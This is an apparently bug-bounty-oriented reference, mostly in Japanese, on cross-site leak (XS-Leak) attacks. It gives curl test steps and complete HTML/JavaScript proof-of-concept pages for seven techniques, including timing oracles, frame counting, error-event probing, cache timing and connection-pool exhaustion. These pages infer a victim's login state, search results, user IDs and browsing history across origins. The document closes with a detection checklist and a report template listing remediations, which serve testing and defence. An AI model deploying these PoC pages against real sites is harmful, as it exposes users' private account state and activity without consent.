# XS-Leak (Cross-Site Leak) Attack Patterns

> PortSwigger Top 10 Web Hacking Techniques 2025: #6, #8
> Bug Bounty Range: $2,000 - $10,000

## Overview

XS-Leak (Cross-Site Leak) は、クロスオリジンのリソースに対してサイドチャネル攻撃を行い、Same-Origin Policy で保護されているはずの情報を推測・漏洩させる攻撃手法の総称。攻撃者は自分のサイトに被害者を誘導し、ブラウザの挙動差異をオラクルとして利用する。

---

## 1. ETag Length Leak

### 概要
サーバーが `ETag` ヘッダーにレスポンスボディのハッシュや長さに基づく値を含める場合、`Content-Length` の差異がETagに反映される。これにより、認証済みユーザーのデータ有無を判定できる。

### 前提条件
- ターゲットがETagをレスポンスに含める
- ETagがContent-Lengthやボディ内容に依存する
- CORS制約を回避可能な状況（またはキャッシュを利用）

### 検出ロジック
```
1. 認証済みセッションでエンドポイントにアクセス → ETag値を記録
2. 未認証でアクセス → ETag値を記録
3. ETag値が異なる → レスポンスサイズが異なる → 認証状態推測可能
4. 検索パラメータ付きで繰り返し → 検索結果の有無を推測
```

### テスト手順
```bash
# Step 1: 認証済みリクエストのETagを確認
curl -s -D - "https://target.com/api/search?q=test" \
  -H "Cookie: session=VALID_SESSION" | grep -i etag

# Step 2: 未認証リクエストのETagを確認
curl -s -D - "https://target.com/api/search?q=test" | grep -i etag

# Step 3: 異なる検索クエリでETagの変化を確認
for query in "admin" "user123" "secret"; do
  echo "Query: $query"
  curl -s -D - "https://target.com/api/search?q=$query" \
    -H "Cookie: session=VALID_SESSION" | grep -i etag
done
```

### PoC テンプレート
```html
<!DOCTYPE html>
<html>
<head><title>ETag Length Leak PoC</title></head>
<body>
<script>
// ETagを直接読めない場合、タイミング差異でレスポンスサイズを推測
async function measureResponseSize(url) {
  const start = performance.now();
  try {
    await fetch(url, { mode: 'no-cors', credentials: 'include' });
  } catch(e) {}
  const end = performance.now();
  return end - start;
}

async function leak() {
  const baseUrl = 'https://target.com/api/search?q=';
  const queries = ['admin', 'user123', 'nonexistent_user_xyz'];

  for (const q of queries) {
    const times = [];
    for (let i = 0; i < 50; i++) {
      times.push(await measureResponseSize(baseUrl + q));
    }
    const avg = times.reduce((a, b) => a + b) / times.length;
    console.log(`Query "${q}": avg=${avg.toFixed(2)}ms`);
  }
}

leak();
</script>
</body>
</html>
```

---

## 2. Cross-Origin Redirect Leak

### 概要
Chromiumの接続プール優先アルゴリズムの挙動を利用して、クロスオリジンのリダイレクト先ホスト名を推測する。リダイレクト先ホストへの既存接続の有無がタイミングに影響する。

### 攻撃フロー
```
1. 攻撃者サイトから候補ホストに事前接続を確立
2. ターゲットのリダイレクトエンドポイントにリクエスト送信（no-cors）
3. リダイレクト先が事前接続ホストと一致 → 高速（接続再利用）
4. 一致しない → 低速（新規接続）
5. タイミング差異からリダイレクト先を推測
```

### 検出ロジック
```
1. 認証状態によりリダイレクト先が変わるエンドポイントを特定
2. 例: /login → 認証済みは /dashboard、未認証は /login-page
3. /oauth/callback → 接続済みサービスによりリダイレクト先が変化
```

### PoC テンプレート
```html
<!DOCTYPE html>
<html>
<head><title>Cross-Origin Redirect Leak PoC</title></head>
<body>
<script>
async function probeRedirectTarget(targetUrl, candidateHosts) {
  const results = {};

  for (const host of candidateHosts) {
    // Step 1: 候補ホストへの接続をウォームアップ
    const warmupUrl = `https://${host}/favicon.ico`;
    for (let i = 0; i < 3; i++) {
      try {
        await fetch(warmupUrl, { mode: 'no-cors' });
      } catch(e) {}
    }

    // Step 2: ターゲットURLにリクエスト（リダイレクト追跡）
    const times = [];
    for (let i = 0; i < 20; i++) {
      const start = performance.now();
      try {
        await fetch(targetUrl, {
          mode: 'no-cors',
          credentials: 'include',
          redirect: 'follow'
        });
      } catch(e) {}
      times.push(performance.now() - start);
    }

    const avg = times.reduce((a, b) => a + b) / times.length;
    results[host] = avg;
    console.log(`Host ${host}: avg=${avg.toFixed(2)}ms`);

    // クールダウン
    await new Promise(r => setTimeout(r, 500));
  }

  // 最も高速なホストがリダイレクト先の可能性が高い
  const sorted = Object.entries(results).sort((a, b) => a[1] - b[1]);
  console.log('Most likely redirect target:', sorted[0][0]);
  return results;
}

probeRedirectTarget(
  'https://target.com/oauth/redirect',
  ['accounts.google.com', 'login.microsoftonline.com', 'github.com']
);
</script>
</body>
</html>
```

---

## 3. Timing Oracle

### 概要
認証状態によるレスポンス時間の差異をクロスオリジンから測定し、認証状態を推測する。統計的手法（100回測定 + t検定）で有意差を判定する。

### 攻撃シナリオ
```
- ユーザーが特定サービスにログイン済みかどうかを判定
- 特定の検索結果が存在するかどうかを判定
- 特定のリソースへのアクセス権限を判定
```

### 検出ロジック
```
1. ターゲットの認証済み/未認証で応答時間が異なるエンドポイントを特定
2. 典型例:
   - /api/profile → 認証済み: 50ms (データ返却), 未認証: 5ms (401即返却)
   - /search?q=X → 結果あり: 100ms, 結果なし: 10ms
3. クロスオリジンから fetch(no-cors) で時間を測定
4. 100回以上測定し、t検定で有意差 (p < 0.05) を確認
```

### テスト手順
```bash
# Step 1: レスポンス時間差異の存在確認
# 認証済み
for i in $(seq 1 20); do
  curl -s -o /dev/null -w "%{time_total}\n" \
    "https://target.com/api/profile" \
    -H "Cookie: session=VALID"
done > /tmp/authed_times.txt

# 未認証
for i in $(seq 1 20); do
  curl -s -o /dev/null -w "%{time_total}\n" \
    "https://target.com/api/profile"
done > /tmp/unauthed_times.txt

# Step 2: 統計比較
python3 -c "
import statistics
authed = [float(x) for x in open('/tmp/authed_times.txt').readlines()]
unauthed = [float(x) for x in open('/tmp/unauthed_times.txt').readlines()]
print(f'Authed: mean={statistics.mean(authed):.4f}, stdev={statistics.stdev(authed):.4f}')
print(f'Unauthed: mean={statistics.mean(unauthed):.4f}, stdev={statistics.stdev(unauthed):.4f}')
from scipy import stats
t_stat, p_value = stats.ttest_ind(authed, unauthed)
print(f't-stat={t_stat:.4f}, p-value={p_value:.6f}')
print('VULNERABLE' if p_value < 0.05 else 'NOT VULNERABLE')
"
```

### PoC テンプレート
```html
<!DOCTYPE html>
<html>
<head><title>Timing Oracle PoC</title></head>
<body>
<div id="status">Measuring...</div>
<div id="result"></div>
<script>
async function measure(url, iterations = 100) {
  const times = [];
  for (let i = 0; i < iterations; i++) {
    // キャッシュバスター
    const cacheBuster = `${url}${url.includes('?') ? '&' : '?'}_cb=${Date.now()}_${i}`;
    const start = performance.now();
    try {
      await fetch(cacheBuster, { mode: 'no-cors', credentials: 'include' });
    } catch(e) {}
    times.push(performance.now() - start);

    if (i % 10 === 0) {
      document.getElementById('status').textContent = `Measuring: ${i}/${iterations}`;
    }
  }
  return times;
}

// Welch's t-test implementation
function tTest(a, b) {
  const meanA = a.reduce((s, v) => s + v) / a.length;
  const meanB = b.reduce((s, v) => s + v) / b.length;
  const varA = a.reduce((s, v) => s + (v - meanA) ** 2, 0) / (a.length - 1);
  const varB = b.reduce((s, v) => s + (v - meanB) ** 2, 0) / (b.length - 1);
  const se = Math.sqrt(varA / a.length + varB / b.length);
  const tStat = (meanA - meanB) / se;
  return { tStat, meanA, meanB, se };
}

async function exploit() {
  // エンドポイント1: 認証が必要なエンドポイント
  const targetUrl = 'https://target.com/api/me';
  // エンドポイント2: ベースライン（認証不要で応答時間一定）
  const baselineUrl = 'https://target.com/static/favicon.ico';

  const targetTimes = await measure(targetUrl);
  const baselineTimes = await measure(baselineUrl);

  const result = tTest(targetTimes, baselineTimes);

  const output = `
    Target mean: ${result.meanA.toFixed(2)}ms
    Baseline mean: ${result.meanB.toFixed(2)}ms
    t-statistic: ${result.tStat.toFixed(4)}
    Difference: ${(result.meanA - result.meanB).toFixed(2)}ms
    Verdict: ${Math.abs(result.tStat) > 1.96 ? 'SIGNIFICANT DIFFERENCE (user likely logged in)' : 'No significant difference'}
  `;

  document.getElementById('status').textContent = 'Complete';
  document.getElementById('result').textContent = output;
  console.log(output);
}

exploit();
</script>
</body>
</html>
```

---

## 4. Frame Count Leak

### 概要
`window.length` プロパティはクロスオリジンでも読み取り可能で、ページ内のiframe数を返す。認証状態やデータの有無によってiframe数が変わるページで情報漏洩が発生する。

### 攻撃パターン
```
- ログインページ: iframe 0個 / ダッシュボード: iframe 3個 → ログイン状態判定
- 検索結果: 結果あり → 結果ごとに iframe → 件数推測
- メール画面: メール本文表示用 iframe → メールの有無
```

### 検出ロジック
```bash
# Step 1: ターゲットのiframe数を認証済み/未認証で確認
# 認証済み
curl -s "https://target.com/dashboard" -H "Cookie: session=VALID" | \
  grep -c '<iframe'

# 未認証
curl -s "https://target.com/dashboard" | grep -c '<iframe'

# 差異があれば XS-Leak の可能性あり
```

### PoC テンプレート
```html
<!DOCTYPE html>
<html>
<head><title>Frame Count Leak PoC</title></head>
<body>
<script>
function leakFrameCount(url) {
  return new Promise((resolve) => {
    const w = window.open(url);
    // ページ読み込み完了を待つ
    setTimeout(() => {
      try {
        const count = w.length; // クロスオリジンでも読み取り可能
        console.log(`URL: ${url}, frame count: ${count}`);
        resolve(count);
      } catch(e) {
        console.error('Error:', e);
        resolve(-1);
      } finally {
        w.close();
      }
    }, 3000);
  });
}

async function exploit() {
  // パターン1: ログイン状態の判定
  const count = await leakFrameCount('https://target.com/dashboard');
  if (count > 0) {
    console.log('User is logged in to target.com');
  } else {
    console.log('User is NOT logged in');
  }

  // パターン2: 検索結果の有無
  const searchCount = await leakFrameCount('https://target.com/search?q=confidential');
  console.log(`Search results contain ${searchCount} items`);
}

// ポップアップブロッカーを回避するため、ユーザーアクションが必要
document.body.addEventListener('click', exploit);
document.body.textContent = 'Click anywhere to start the test';
</script>
</body>
</html>
```

---

## 5. Error Events Leak

### 概要
`<img>`, `<script>`, `<link>` などのHTML要素をクロスオリジンリソースに向けた場合、リソースの存在有無や状態コードによって `onload` / `onerror` イベントが発火する。これを利用してリソースの存在確認が可能。

### 攻撃パターン
```
- <img src="https://target.com/api/user/123/avatar">
  → onload: ユーザー123は存在する（アバター画像あり）
  → onerror: ユーザー123は存在しない

- <script src="https://target.com/api/data?callback=cb">
  → onload: 認証済み（データ返却, JSONP形式）
  → onerror: 未認証（401/403, 不正なJS）
```

### PoC テンプレート
```html
<!DOCTYPE html>
<html>
<head><title>Error Events Leak PoC</title></head>
<body>
<div id="results"></div>
<script>
function probeResource(url) {
  return new Promise((resolve) => {
    const img = new Image();
    img.onload = () => resolve({ url, exists: true });
    img.onerror = () => resolve({ url, exists: false });
    img.src = url;
  });
}

function probeScript(url) {
  return new Promise((resolve) => {
    const script = document.createElement('script');
    script.onload = () => {
      resolve({ url, exists: true });
      script.remove();
    };
    script.onerror = () => {
      resolve({ url, exists: false });
      script.remove();
    };
    script.src = url;
    document.head.appendChild(script);
  });
}

async function enumerateUsers() {
  const results = document.getElementById('results');
  const userIds = Array.from({length: 100}, (_, i) => i + 1);

  for (const id of userIds) {
    const result = await probeResource(
      `https://target.com/api/users/${id}/avatar`
    );
    if (result.exists) {
      results.innerHTML += `User ${id}: EXISTS<br>`;
      console.log(`User ${id} exists`);
    }
  }
}

async function checkLoginStatus() {
  // 認証済みのみアクセス可能なリソース
  const result = await probeResource(
    'https://target.com/api/me/avatar'
  );
  console.log('Logged in:', result.exists);
}

enumerateUsers();
</script>
</body>
</html>
```

---

## 6. Cache Timing Leak

### 概要
ブラウザキャッシュのヒット/ミスによるレスポンス時間の差異を利用して、ユーザーが過去に特定のリソースにアクセスしたかどうかを推測する。

### 攻撃フロー
```
1. ターゲットリソースの読み込み時間を測定
2. キャッシュヒット → 高速 (< 5ms)
3. キャッシュミス → 低速 (> 50ms)
4. キャッシュヒット = ユーザーが過去にそのページを訪問済み
```

### 検出ロジック
```bash
# キャッシュヘッダーの確認
curl -s -D - "https://target.com/resource" | grep -i -E "cache-control|etag|expires|vary"

# Cache-Control: no-store が設定されていない場合、キャッシュタイミング攻撃の可能性あり
```

### PoC テンプレート
```html
<!DOCTYPE html>
<html>
<head><title>Cache Timing Leak PoC</title></head>
<body>
<script>
async function isCached(url) {
  // 複数回測定して安定した結果を得る
  const times = [];
  for (let i = 0; i < 10; i++) {
    const start = performance.now();
    try {
      await fetch(url, { mode: 'no-cors', credentials: 'include' });
    } catch(e) {}
    times.push(performance.now() - start);
  }

  // 中央値を使用（外れ値の影響を減らす）
  times.sort((a, b) => a - b);
  const median = times[Math.floor(times.length / 2)];

  return {
    url,
    median,
    cached: median < 10 // 10ms以下ならキャッシュヒットの可能性
  };
}

async function checkVisitedSites() {
  const sites = [
    'https://target.com/internal/dashboard',
    'https://target.com/admin/panel',
    'https://target.com/api/sensitive-data',
  ];

  for (const site of sites) {
    const result = await isCached(site);
    console.log(
      `${result.url}: ${result.median.toFixed(2)}ms - ` +
      `${result.cached ? 'LIKELY CACHED (previously visited)' : 'NOT CACHED'}`
    );
  }
}

checkVisitedSites();
</script>
</body>
</html>
```

---

## 7. Connection Pool Leak

### 概要
ブラウザのHTTP接続プール（ホストあたり最大6接続）を意図的に枯渇させ、新規接続の遅延からクロスオリジンの情報を推測する。

### 攻撃フロー
```
1. ターゲットホストへの接続を5本占有（長時間レスポンスを返すエンドポイント）
2. 6本目の接続でターゲットURLにリクエスト
3. リダイレクトが発生する場合:
   - 同一ホストへのリダイレクト → 接続枯渇で遅延
   - 別ホストへのリダイレクト → 別プールなので高速
4. タイミング差異でリダイレクト先のホストを推測
```

### PoC テンプレート
```html
<!DOCTYPE html>
<html>
<head><title>Connection Pool Leak PoC</title></head>
<body>
<script>
async function exhaustPool(targetHost, count = 5) {
  const connections = [];
  for (let i = 0; i < count; i++) {
    // 長時間応答を返すエンドポイントに接続
    // 攻撃者が制御するサーバーで遅延レスポンスを返す
    const controller = new AbortController();
    const promise = fetch(`https://${targetHost}/slow-endpoint?delay=30000&id=${i}`, {
      mode: 'no-cors',
      credentials: 'include',
      signal: controller.signal
    }).catch(() => {});
    connections.push({ promise, controller });
  }
  return connections;
}

async function probeWithExhaustedPool(targetUrl) {
  const start = performance.now();
  try {
    const controller = new AbortController();
    setTimeout(() => controller.abort(), 5000);
    await fetch(targetUrl, {
      mode: 'no-cors',
      credentials: 'include',
      signal: controller.signal
    });
  } catch(e) {}
  return performance.now() - start;
}

async function exploit() {
  const targetHost = 'target.com';

  // Step 1: 接続プールを枯渇させる
  console.log('Exhausting connection pool...');
  const connections = await exhaustPool(targetHost);

  // Step 2: プローブリクエストを送信
  await new Promise(r => setTimeout(r, 1000));

  const time = await probeWithExhaustedPool(`https://${targetHost}/oauth/redirect`);
  console.log(`Probe time: ${time.toFixed(2)}ms`);

  if (time > 3000) {
    console.log('Redirect stays on same host (connection pool blocked)');
  } else {
    console.log('Redirect goes to different host (new connection pool)');
  }

  // クリーンアップ
  connections.forEach(c => c.controller.abort());
}

exploit();
</script>
</body>
</html>
```

---

## 検出チェックリスト

### 自動スキャン項目
```
[ ] 認証済み/未認証でレスポンスサイズが異なるエンドポイント
[ ] 認証済み/未認証でレスポンス時間が異なるエンドポイント
[ ] ETagヘッダーがContent-Lengthに依存するエンドポイント
[ ] iframe数が動的に変化するページ
[ ] 画像/スクリプトリソースが認証状態で404/200を返すエンドポイント
[ ] Cache-Control: no-store が未設定のセンシティブなエンドポイント
[ ] リダイレクト先が認証状態で変化するエンドポイント
[ ] SameSite=None のCookie設定
[ ] X-Frame-Options / Content-Security-Policy frame-ancestors の欠如
```

### 手動検証のポイント
```
1. ターゲットのAPIエンドポイント一覧を作成
2. 各エンドポイントの認証済み/未認証レスポンスを比較
3. サイズ差異 > 100 bytes のエンドポイントを優先的に調査
4. タイミング差異 > 50ms のエンドポイントを優先的に調査
5. PoC HTML を作成し、実際にクロスオリジンからの漏洩を確認
```

---

## Bug Bounty レポートテンプレート

```
Title: Cross-Site Leak via [Timing Oracle / Frame Count / etc.] on [endpoint]

Severity: Medium-High (CVSS 6.1-7.5)

Description:
The endpoint [URL] exhibits different behavior (response time / frame count /
error events) depending on the user's authentication state. An attacker can
exploit this from a cross-origin page to determine [what information leaks].

Steps to Reproduce:
1. Log in to [target] as a victim user
2. Visit the attacker's page (PoC attached)
3. The PoC page measures [timing / frame count / etc.]
4. The attacker can determine [leaked information]

Impact:
- User authentication state detection (login oracle)
- [Specific data that can be inferred]
- Privacy violation

Remediation:
- Set Cache-Control: no-store on sensitive endpoints
- Use SameSite=Lax or Strict cookies
- Implement consistent response times regardless of auth state
- Set X-Frame-Options: DENY
- Avoid exposing data-dependent values in headers (ETag, Content-Length variations)

Bounty Range: $2,000 - $10,000 depending on impact
```
